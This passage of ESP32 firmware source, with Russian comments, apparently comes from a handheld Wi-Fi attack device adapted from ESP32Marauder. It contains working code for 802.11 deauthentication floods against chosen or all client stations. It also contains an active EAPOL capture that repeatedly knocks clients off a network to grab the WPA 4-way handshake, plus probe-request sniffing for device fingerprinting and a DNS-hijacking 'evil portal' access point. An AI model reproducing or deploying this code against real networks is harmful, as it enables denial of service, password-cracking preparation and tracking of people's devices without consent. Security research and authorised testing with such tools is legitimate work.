  if ((uint32_t)(millis() - deauthLastPacket) < DEAUTH_PERIOD_MS) return;
  deauthLastPacket = millis();

  // Broadcast mode: атакуем ВСЕ станции за один тик
  // (было: 1 станция за тик → каждая получает burst раз в 8×50=400 мс,
  //  клиент успевает переассоциироваться — deauth не работает)
  if (deauthBroadcastMode) {
    for (int i = 0; i < deauthStationCount; i++) {
      if (deauthStations[i].valid) {
        sendDeauthPacket(deauthStations[i].mac, deauthTargetBssid, deauthTargetChannel);
      }
    }
  } else {
    // Directed mode: атакуем одну станцию
    if (deauthCurrentTarget < 0 || deauthCurrentTarget >= deauthStationCount) {
      stopDeauth();
      return;
    }
    sendDeauthPacket(deauthStations[deauthCurrentTarget].mac, deauthTargetBssid, deauthTargetChannel);
  }

  // Обновляем экран раз в 500 мс
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) >= 500) {
    lastDraw = millis();
    char info[32];
    if (deauthLastErr != 0) {
      snprintf(info, sizeof info, "ERR: %d", deauthLastErr);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString(info, 4, 56, 1);
    } else {
      snprintf(info, sizeof info, "Sent: %d", deauthPacketCount);
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
      spr.drawString(info, 4, 56, 1);
    }
    spr.pushSprite(0, 0);
  }
}

// --- Навигация по списку станций ---
// (deauthSelectedStation, deauthStationScroll, deauthTargetNetIdx объявлены в globals)

void handleStationNav(int d) {
  if (!d) return;
  // +1 для опции "Broadcast All" в конце списка (карусель по count+1)
  deauthSelectedStation = carouselIdx(deauthSelectedStation, deauthStationCount + 1, d);
  drawStationList();
}

void drawStationList() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  // Заголовок: SSID целевой точки
  char title[33];
  strncpy(title, apSSIDBuf[deauthTargetNetIdx], 32);
  title[32] = 0;
  spr.drawString(title, 2, 2, 1);

  if (deauthStationCount == 0) {
    spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    spr.drawString("No stations yet...", 4, 30, 1);
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString("Sniffing...", 4, 42, 1);
    spr.drawString("OK=nothing BACK", 4, HINT_Y, 1);
    spr.pushSprite(0, 0);
    return;
  }

  const int TOP = LIST_TOP, STEP = LIST_STEP, VISIBLE = LIST_VISIBLE;
  // Прокрутка через calcScroll (единая сетка; +1 позиция "Broadcast All")
  int totalItems = deauthStationCount + 1;
  deauthStationScroll = calcScroll(deauthSelectedStation, totalItems, VISIBLE);

  for (int i = 0; i < VISIBLE; i++) {
    int idx = deauthStationScroll + i;
    if (idx >= totalItems) break;
    int y = TOP + i * STEP;

    // Последняя позиция = "Broadcast All"
    if (idx >= deauthStationCount) {
      if (idx == deauthSelectedStation) {
        spr.fillRect(0, y - 1, 158, STEP, TFT_RED);
        spr.setTextColor(TFT_WHITE, TFT_RED);
      } else {
        spr.setTextColor(TFT_RED, TFT_BLACK);
      }
      spr.drawString(">> BROADCAST ALL <<", 4, y, 1);
    } else {
      // Обычная станция
      if (idx == deauthSelectedStation) {
        spr.fillRect(0, y - 1, 158, STEP, TFT_WHITE);
        spr.setTextColor(TFT_BLACK, TFT_WHITE);
      } else {
        spr.setTextColor(TFT_WHITE, TFT_BLACK);
      }
      char macStr[20];
      snprintf(macStr, sizeof macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
               deauthStations[idx].mac[0], deauthStations[idx].mac[1],
               deauthStations[idx].mac[2], deauthStations[idx].mac[3],
               deauthStations[idx].mac[4], deauthStations[idx].mac[5]);
      spr.drawString(macStr, 4, y, 1);
    }
  }

  if (totalItems > VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", deauthSelectedStation + 1, totalItems);
    spr.drawString(info, 128, 2, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=deauth BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// ============================ EAPOL SNIFFER ============================
// Порт концепции WIFI_SCAN_EAPOL/eapolSnifferCallback из ESP32Marauder
// (WiFiScan.cpp:10660). Упрощено под наше железо: без LinkedList/PSRAM/SD —
// считаем handshake-сообщения по BSSID цели.
static void eapolSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 40) return;
  uint8_t* p = pkt->payload;

  // Только кадры целевой точки (Addr3 = BSSID для data)
  if (memcmp(&p[16], eapolTargetBssid, 6) != 0) return;

  if (type == WIFI_PKT_MGMT) {
    if (p[0] == 0x80) { eapolBeacons++; eapolLast = millis(); }  // Beacon
    return;
  }
  if (type != WIFI_PKT_DATA) return;

  // EAPOL = ethertype 0x888e на offset 30 (QoS-заголовок 24+6+... ) или 32
  int off = -1;
  if (p[30] == 0x88 && p[31] == 0x8e) off = 32;
  else if (p[32] == 0x88 && p[33] == 0x8e) off = 34;
  if (off < 0) return;

  eapolCount++;
  eapolLast = millis();

  // Key Info (offset+5): классификация msg 1..4 (порт логики Marauder'а)
  int ki = off + 5;
  if (ki + 1 < len) {
    uint16_t key_info = (p[ki] << 8) | p[ki + 1];
    bool ack  = key_info & (1 << 7);
    bool mic  = key_info & (1 << 8);
    bool sec  = key_info & (1 << 9);
    uint8_t bit = 0;
    if (ack && !mic && !sec) bit = 0;          // msg 1
    else if (!ack && mic && !sec) bit = 1;     // msg 2
    else if (ack && mic && sec) bit = 2;       // msg 3
    else if (!ack && mic && sec) bit = 3;      // msg 4
    else return;
    eapolMsgMask |= (1 << bit);
  }
}

// Старт: скан списка точек (как deauth-скан), OK на точке → сниффер на её канале
void startEapolScanMode() {
  eapolScanMode = true;
  startWifiScanAsEapol();
}

void startWifiScanAsEapol() {
  deauthScanMode = false;
  scanInProgress = true;
  scanEmpty = false;
  scanStart = millis();
  apCount = 0;
  wifiSelected = 0;

  stopAP();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  scanAttempt = 0;
  if (!kickWifiScan()) {
    scanInProgress = false;
    scanEmpty = true;
    eapolScanMode = false;
    logErr(-1, "scan start");
    showScanFailed();
    return;
  }
  curScreen = SCR_WIFI_SCAN;   // переиспользуем экран списка; флаг eapolScanMode

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("EAPOL: target", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(L("Scanning...","Skaniru..."), 20, 35, 2);
  spr.pushSprite(0, 0);
}

// forward-decl: станционный список EAPOL-фазы (определение ниже у openStationList)
static int lastStationCount;

// Активный сниффер на канале цели: OK на точке -> список станций (sniff),
// OK на станции -> directed/broadcast deauth-бурст, пока snifferCb считает msgs.
void startEapolSniff(int netIdx) {
  if (netIdx < 0 || netIdx >= apCount) return;
  uint8_t* bssid = WiFi.BSSID(netIdx);
  if (bssid) memcpy(eapolTargetBssid, bssid, 6);
  eapolChannel = apChannel[netIdx];
  deauthTargetNetIdx = netIdx;

  eapolCount = 0;
  eapolMsgMask = 0;
  eapolBeacons = 0;
  eapolDeauthCount = 0;
  eapolDeauthLast = 0;
  eapolLast = millis();
  eapolActiveDeauth = false;

  deauthStationCount = 0;
  deauthSelectedStation = 0;
  lastStationCount = -1;
  memset(deauthStations, 0, sizeof deauthStations);

  // Пассивная фаза: слушаем канал цели в STA-промилиокуме, собираем станции
  stopAP();
  stopSniffing();
  applyWifiStorageOnce();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  startSniffing(eapolChannel);

  curScreen = SCR_EAPOL_STATIONS;
  drawStationList();
}

// Запуск активной фазы: AP-режим на канале цели (TX deauth) + promiscuous RX.
// КРИТИЧНО: в AP-режиме канал задаётся в ap_config.ap.channel ДО start —
// esp_wifi_set_channel() в чистом AP не применяется (корень бага v2.0.2:
// приём жил на канале 1, EAPOL=0, а счётчик DA рос, т.к. TX считался всегда).
void startEapolDeauth(bool bcast) {
  if (!bcast && (deauthSelectedStation >= deauthStationCount ||
                 !deauthStations[deauthSelectedStation].valid)) return;
  eapolBroadcast = bcast;
  eapolStationIdx = deauthSelectedStation;

  stopSniffing();
  esp_wifi_stop();
  delay(50);

  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  wifi_config_t ap_config = {};
  ap_config.ap.ssid_hidden = 1;
  ap_config.ap.beacon_interval = 10000;
  ap_config.ap.ssid_len = 0;
  ap_config.ap.channel = eapolChannel;

  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_config);
  esp_wifi_start();
  delay(50);

  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_max_tx_power(80);  // 20 dBm, как Marauder
  esp_wifi_set_promiscuous(true);

  eapolDeauthLast = 0;
  eapolActiveDeauth = true;

  curScreen = SCR_EAPOL;
  drawEapolScreen();
}

void stopEapolSniff() {
  eapolActiveDeauth = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  // Снимаем служебную AP (TX-канал deauth) и возвращаем STA-по умолчанию.
  // esp_wifi_set_mode после esp_wifi_stop не применяется (ESP_ERR_WIFI_NOT_STARTED),
  // поэтому порядок: stop -> set_mode -> start.
  esp_wifi_stop();
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
}

void drawEapolScreen() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  char line[40];
  snprintf(line, sizeof line, "EAPOL: %s", apSSIDBuf[wifiSelected][0] ? apSSIDBuf[wifiSelected] : "<hidden>");
  fitText(line, sizeof line, 156);
  spr.drawString(line, 2, 2, 1);

  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  snprintf(line, sizeof line, "Ch %d", eapolChannel);
  spr.drawString(line, 4, 16, 1);

  snprintf(line, sizeof line, "EAPOL frames: %d", (int)eapolCount);
  spr.setTextColor((uint8_t)eapolCount ? TFT_GREEN : TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 28, 1);

  // Handshake: 4 индикатора (msg1..msg4)
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("4-way:", 4, 40, 1);
  for (int i = 0; i < 4; i++) {
    bool got = ((uint8_t)eapolMsgMask >> i) & 1;
    spr.setTextColor(got ? TFT_GREEN : TFT_DARKGREY, TFT_BLACK);
    char box[4];
    snprintf(box, sizeof box, "%d", i + 1);
    spr.drawString(box, 52 + i * 10, 40, 1);
  }

  snprintf(line, sizeof line, "Beacons: %d  DA: %d", (int)eapolBeacons, (int)eapolDeauthCount);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 52, 1);

  if ((uint8_t)eapolMsgMask == 0x0F) {
    spr.setTextColor(TFT_GREEN, TFT_BLACK);
    spr.drawString("HANDSHAKE CAPTURED!", 4, 60, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void tickEapol() {
  // === ACTIVE EAPOL (порт режима 23 Marauder'а) ===
  // Каждые 2 с — deauth-бурст (directed по выбранной станции или broadcast):
  // клиент роняет соединение и переподключается, 4-way проходит перед нами.
  // Классификацию msgs ведёт snifferCb (eapolActiveDeauth).
  uint32_t now = millis();
  if ((uint32_t)(now - eapolDeauthLast) >= 2000) {
    eapolDeauthLast = now;
    if (eapolBroadcast) {
      for (int i = 0; i < deauthStationCount; i++)
        if (deauthStations[i].valid)
          sendDeauthPacket(deauthStations[i].mac, eapolTargetBssid, eapolChannel);
      if (deauthStationCount == 0) {
        static const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        sendDeauthPacket(bcast, eapolTargetBssid, eapolChannel);
      }
    } else if (eapolStationIdx >= 0 && eapolStationIdx < deauthStationCount &&
               deauthStations[eapolStationIdx].valid) {
      sendDeauthPacket(deauthStations[eapolStationIdx].mac, eapolTargetBssid, eapolChannel);
    }
    eapolDeauthCount++;
  }
  static uint32_t lastDraw = 0;
  if ((uint32_t)(now - lastDraw) < 500) return;
  lastDraw = now;
  drawEapolScreen();
}

// ============================ PROBE SNIFF ============================
// Порт WIFI_SCAN_PROBE (режим 1). Пассивный снаф probe request'ов: устройства
// сами кричат список сохранённых сетей + свой MAC. Device fingerprinting.
static void probeSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* p = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  probeLast = millis();
  if (p[0] == 0x80) { probeBeacons++; return; }
  if (p[0] != 0x40) return;              // probe request
  if (len < 27) return;
  probeCount++;

  // SSID: после fixed params (24) + capabilities (2) => offset 26, tag 0
  int off = 26;
  if (p[off] != 0x00) return;
  int slen = p[off + 1];
  if (slen <= 0 || slen > 32 || off + 2 + slen > len) return;

  // Дедуп по (MAC, SSID)
  uint8_t* mac = &p[10];
  for (int i = 0; i < probeUnique; i++) {
    if (memcmp(probeList[i].mac, mac, 6) == 0 &&
        strncmp(probeList[i].ssid, (const char*)&p[off + 2], slen) == 0 &&
        probeList[i].ssid[slen] == '\0') {
      probeList[i].rssi = pkt->rx_ctrl.rssi;
      probeList[i].seen = millis();
      return;
    }
  }
  int idx;
  if (probeUnique < PROBE_MAX) idx = probeUnique++;
  else {
    uint32_t oldest = UINT32_MAX; idx = 0;
    for (int i = 0; i < PROBE_MAX; i++)
      if (probeList[i].seen < oldest) { oldest = probeList[i].seen; idx = i; }
  }
  memcpy(probeList[idx].mac, mac, 6);
  memcpy(probeList[idx].ssid, &p[off + 2], slen);
  probeList[idx].ssid[slen] = '\0';
  probeList[idx].rssi = pkt->rx_ctrl.rssi;
  probeList[idx].seen = millis();
}

void startProbeSniff() {
  probeCount = 0;
  probeBeacons = 0;
  probeUnique = 0;
  probeLast = millis();
  memset(probeList, 0, sizeof probeList);

  stopAP();
  stopSniffing();
  applyWifiStorageOnce();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&probeSnifferCb);
  esp_wifi_set_promiscuous(true);
  snifferEnabled = true;
  pmHopMode = false;

  curScreen = SCR_PROBE_RUN;
  drawProbeScreen();
}

void tickProbe() {
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) < 500) return;
  lastDraw = millis();
  drawProbeScreen();
}

void drawProbeScreen() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(L("Probe Sniff","Probe Snif"), 2, 2, 1);

  char line[40];
  snprintf(line, sizeof line, "Probes: %d  Net: %d", (int)probeCount, (int)probeBeacons);
  spr.setTextColor((uint32_t)probeCount ? TFT_GREEN : TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 14, 1);

  // Печатаем последние записи, вписываясь в экран
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  int shown = 0;
  for (int i = probeUnique - 1; i >= 0 && shown < 4; i--) {
    char e[30];
    snprintf(e, sizeof e, "%02X:%02X %s", probeList[i].mac[4], probeList[i].mac[5], probeList[i].ssid);
    fitText(e, sizeof e, 156);
    spr.drawString(e, 2, 26 + shown * 10, 1);
    shown++;
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// ============================ PACKET MONITOR ============================
// Порт WIFI_PACKET_MONITOR (режим 7): поток кадров всех типов + статистика.
const char* PM_ITEMS[] = {"START", "Hop channels:"};

static void pmSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  pmFrames++;
  pmLast = millis();
  pmLastRssi = pkt->rx_ctrl.rssi;
  if (type == WIFI_PKT_MGMT) pmMgmt++;
  else if (type == WIFI_PKT_DATA) pmData++;
  else pmCtrl++;

  uint8_t* p = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len >= 16)
    snprintf(pmLastSrc, sizeof pmLastSrc, "%02X:%02X:%02X:%02X:%02X:%02X",
             p[10], p[11], p[12], p[13], p[14], p[15]);
}

void openPMMenu() {
  curScreen = SCR_PM_MENU;
  enterSub(PM_ITEMS, 2);
  drawSubPM();
}

void drawSubPM() {
  int scroll = calcScroll(subSel, subCount, LIST_VISIBLE);
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(L("Packet Monitor","Monitor Pktov"), 2, 2, 1);
  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scroll + i;
    if (idx >= subCount) break;
    int y = LIST_TOP + i * LIST_STEP;
    if (idx == subSel) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    char buf[40];
    if (idx == 1) snprintf(buf, sizeof buf, "Hop: %s", pmHopMode ? "ON" : "OFF");
    else strlcpy(buf, PM_ITEMS[idx], sizeof buf);
    spr.drawString(buf, 4, y, 1);
  }
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=edit BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void togglePMHop() {
  pmHopMode = !pmHopMode;
  drawSubPM();
}

void startPacketMonitor() {
  pmFrames = 0; pmMgmt = 0; pmData = 0; pmCtrl = 0;
  pmLastSrc[0] = '\0';
  pmLast = millis();

  stopAP();
  stopSniffing();
  applyWifiStorageOnce();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_ALL };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&pmSnifferCb);
  esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  snifferEnabled = true;

  curScreen = SCR_PM_RUN;
  drawPmScreen();
}

void tickPacketMonitor(int d) {
  // Энкодер крутит канал
  if (d) {
    pmHopMode = false;
    static uint8_t pmCh = 6;
    pmCh = (uint8_t)carouselIdx((int)pmCh - 1, 13, d) + 1;
    esp_wifi_set_channel(pmCh, WIFI_SECOND_CHAN_NONE);
  }
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) < 300) return;
  lastDraw = millis();
  drawPmScreen();
}

void drawPmScreen() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  uint8_t ch = 0; wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
  esp_wifi_get_channel(&ch, &sec);
  char line[40];
  snprintf(line, sizeof line, "PktMon  Ch %d%s", ch, pmHopMode ? " HOP" : "");
  spr.drawString(line, 2, 2, 1);

  snprintf(line, sizeof line, "Frames: %lu", (unsigned long)pmFrames);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  spr.drawString(line, 4, 14, 1);

  snprintf(line, sizeof line, "MGMT %lu DATA %lu", (unsigned long)pmMgmt, (unsigned long)pmData);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 26, 1);

  snprintf(line, sizeof line, "CTRL %lu  %d dBm", (unsigned long)pmCtrl, (int)pmLastRssi);
  spr.drawString(line, 4, 38, 1);

  snprintf(line, sizeof line, "Last: %s", pmLastSrc[0] ? pmLastSrc : "-");
  spr.setTextColor(TFT_YELLOW, TFT_BLACK);
  spr.drawString(line, 4, 50, 1);

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("ENC=ch BACK=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// ============================ EVIL PORTAL ============================
// Порт WIFI_SCAN_EVIL_PORTAL (режим 30), упрощённый: AP + DNS capture +
// HTTP-захватная страница. ДАННЫЕ ВВОДИТ САМ ПОЛЬЗОВАТЕЛЬ, страница
// помечена как тестовая. Никакой скрытой эксфильтрации.
const char* EP_ITEMS[] = {"START", "SSID:"};

static const char EP_INDEX[] = R"rawliteral(<!doctype html><html><head><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>NETWORK TEST</title></head><body style="font-family:sans-serif;background:#111;color:#eee;padding:16px">
<h2 style="color:#e33">[TEST LAB] MARADER capture page</h2>
<p>This is an authorized network-test captive page. Data is entered by the owner of the device. Do not enter real credentials.</p>
<form method=POST action=/login>
<label>Device name</label><br><input name=dev style="width:95%;padding:8px"><br><br>
<label>Note</label><br><input name=note style="width:95%;padding:8px"><br><br>
<button style="padding:10px 16px">Continue</button>
</form></body></html>)rawliteral";

static const char EP_OK[] = R"rawliteral(<!doctype html><html><head><meta charset=utf-8><title>OK</title></head>
<body style="font-family:sans-serif;background:#111;color:#0f0;padding:24px"><h2>Captured (test lab)</h2>
<p>You can close this page.</p></body></html>)rawliteral";

static void epHandlePost() {
  epHits++;
  String dev = epServer->arg("dev");
  String note = epServer->arg("note");
  // Санитизация перед показом на маленьком экране
  snprintf(epLog, sizeof epLog, "dev=%.20s note=%.30s", dev.c_str(), note.c_str());
  for (char* c = epLog; *c; c++) if (*c < 32 || *c > 126) *c = '?';
  epServer->send(200, "text/html", EP_OK);
}

void openEPMenu() {
  curScreen = SCR_EP_MENU;
  enterSub(EP_ITEMS, 2);
  drawSubPM();  // тот же generic-рендер
}

void startEvilPortal() {
  stopAP();
  stopSniffing();
  WiFi.mode(WIFI_AP);
  WiFi.softAP(apSSID, strlen(apPass) >= 8 ? apPass : NULL);
  delay(100);

  // DNS capture: все запросы -> на IP точки
  if (!epDns) epDns = new DNSServer();
  epDns->setErrorReplyCode(DNSReplyCode::NoError);
  epDns->start(53, "*", WiFi.softAPIP());

  if (!epServer) epServer = new WebServer(80);
  epServer->on("/", HTTP_GET, []() { epServer->send(200, "text/html", EP_INDEX); });
  epServer->on("/login", HTTP_POST, epHandlePost);
  epServer->onNotFound([]() { epServer->send(200, "text/html", EP_INDEX); });
  epServer->begin();

  epRunning = true;
  epHits = 0;
  epLog[0] = '\0';

  curScreen = SCR_EP_RUN;
  drawEpScreen();
}

void stopEvilPortal() {
  if (!epRunning) return;
  epRunning = false;
  if (epServer) { epServer->close(); }
  if (epDns) epDns->stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

void epTick() {
  if (!epRunning) return;
  if (epDns) epDns->processNextRequest();
  if (epServer) epServer->handleClient();
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) < 500) return;
  lastDraw = millis();
  drawEpScreen();
}

void drawEpScreen() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  char line[40];
  snprintf(line, sizeof line, "Portal: %s", apSSID);
  fitText(line, sizeof line, 156);
  spr.drawString(line, 2, 2, 1);

  snprintf(line, sizeof line, "IP %s", WiFi.softAPIP().toString().c_str());
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 14, 1);

  snprintf(line, sizeof line, "Clients: %d  Hits: %d", WiFi.softAPgetStationNum(), epHits);
  spr.setTextColor(epHits ? TFT_GREEN : TFT_WHITE, TFT_BLACK);
  spr.drawString(line, 4, 26, 1);

  if (epLog[0]) {
    spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    char l1[40], l2[40];
    snprintf(l1, sizeof l1, "%.38s", epLog);
    snprintf(l2, sizeof l2, "%.38s", epLog + 38);
    spr.drawString(l1, 4, 38, 1);
    if (l2[0]) spr.drawString(l2, 4, 48, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

// Открыть список станций для выбранной точки (запускает sniffing)
void openStationList(int netIdx) {
  if (netIdx < 0 || netIdx >= apCount) return;
  deauthTargetNetIdx = netIdx;

  // Сохраняем BSSID и канал целевой точки
  uint8_t* bssid = WiFi.BSSID(netIdx);
  if (bssid) memcpy(deauthTargetBssid, bssid, 6);
  deauthTargetChannel = apChannel[netIdx];  // из кэша скана

  // Сбрасываем список станций
  deauthStationCount = 0;
  deauthSelectedStation = 0;
  deauthStationScroll = 0;
  lastStationCount = -1;  // форс-первый рендер
  memset(deauthStations, 0, sizeof(deauthStations));
  deauthStartTime = millis();

  // Включаем sniffing на канале точки
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  startSniffing(deauthTargetChannel);

  curScreen = SCR_DEAUTH_STATIONS;
  drawStationList();
}

// Запуск deauth-сканирования из главного меню
void startDeauthScan() {
  deauthScanMode = true;
  eapolScanMode = false;
  scanInProgress = true;
  scanEmpty = false;
  scanStart = millis();
  apCount = 0;
  wifiSelected = 0;
  deauthStationScroll = 0;

  stopAP();  // AP гасим ЯВНО: смена режима иначе убивает точку молча
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  wifiSelected = 0;
  scanAttempt = 0;
  // 120 мс/канал вместо дефолтных 300: круг 13 каналов быстрее ~в 2.5 раза.
  // passive=false сознательно: прибор активный, скрытые SSID должны видеться.
  if (!kickWifiScan()) {
    scanInProgress = false;
    scanEmpty = true;
    logErr(-1, "scan start");
    showScanFailed();
    curScreen = SCR_DEAUTH_SCAN;
    return;
  }

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Deauth: target", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(L("Scanning...","Skaniru..."), 20, 35, 2);
  spr.pushSprite(0, 0);

  curScreen = SCR_DEAUTH_SCAN;  // ставим ПОСЛЕ запуска скана
}

// ============================ WIFI SCAN ============================
void startWifiScan() {
  curScreen = SCR_WIFI_SCAN;
  deauthScanMode = false;   // сброс: обычный скан
  eapolScanMode = false;
  scanInProgress = true;
  scanEmpty = false;
  scanStart = millis();
  apCount = 0;
  wifiSelected = 0;

  stopAP();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  scanAttempt = 0;
  if (!kickWifiScan()) {
    scanInProgress = false;
    scanEmpty = true;
    logErr(-1, "scan start");
    showScanFailed();
    return;
  }

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("WiFi Scan", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(L("Scanning...","Skaniru..."), 20, 35, 2);
  spr.pushSprite(0, 0);
}

// Повторить скан (OK на пустом/ошибочном экране)
void rescanWifi() {
  if (eapolScanMode) startWifiScanAsEapol();
  else if (deauthScanMode) startDeauthScan();
  else startWifiScan();
}

void handleWifiScan() {
  if (!scanInProgress) return;

  int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    if ((uint32_t)(millis() - scanStart) > 15000) {
      WiFi.scanDelete();
      // Таймаут — та же причина, что и FAILED: чистим и ретраим
      if (scanAttempt + 1 < scanRetries && kickWifiScan()) {
        scanAttempt++;
        scanStart = millis();
        return;
      }
      scanInProgress = false;
      scanEmpty = true;
      showScanTimeout();
    }
    return;
  }
  if (n == WIFI_SCAN_FAILED) {
    // Ретрай: FAILED чаще всего «грязный handle»/радио после BLE, а не «нет сетей».
    if (scanAttempt + 1 < scanRetries && kickWifiScan()) {
      scanAttempt++;
      scanStart = millis();
      char line[24];
      snprintf(line, sizeof line, L("Retry %d", "Povtor %d"), scanAttempt + 1);
      spr.fillSprite(TFT_BLACK);
      spr.setTextColor(TFT_YELLOW, TFT_BLACK);
      spr.drawString(line, 40, 35, 2);
      spr.pushSprite(0, 0);
      return;
    }
    scanInProgress = false;
    scanEmpty = true;
    logErr(-1, "scanComplete");
    showScanFailed();
    return;
  }

  apCount = min(n, AP_CAP);  // clamp to buffer size (OOB fix)
  for (int i = 0; i < apCount; i++) {
    String s = WiFi.SSID(i);
    s.toCharArray(apSSIDBuf[i], 33);
    apRSSI[i] = WiFi.RSSI(i);
    apChannel[i] = WiFi.channel(i);
  }
  WiFi.scanDelete();
  scanInProgress = false;
  scanEmpty = (apCount == 0);
  wifiSelected = 0;
  if (scanEmpty) showNoNetworks();
  else drawWifiResults();
}

void drawWifiResults() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(eapolScanMode ? L("EAPOL: target","EAPOL: cel") : (deauthScanMode ? L("Deauth: target","Deauth: cel") : L("WiFi Networks","Seti WiFi")), 2, 2, 1);

  if (apCount == 0) { showNoNetworks(); return; }

  int scroll = calcScroll(wifiSelected, apCount, LIST_VISIBLE);

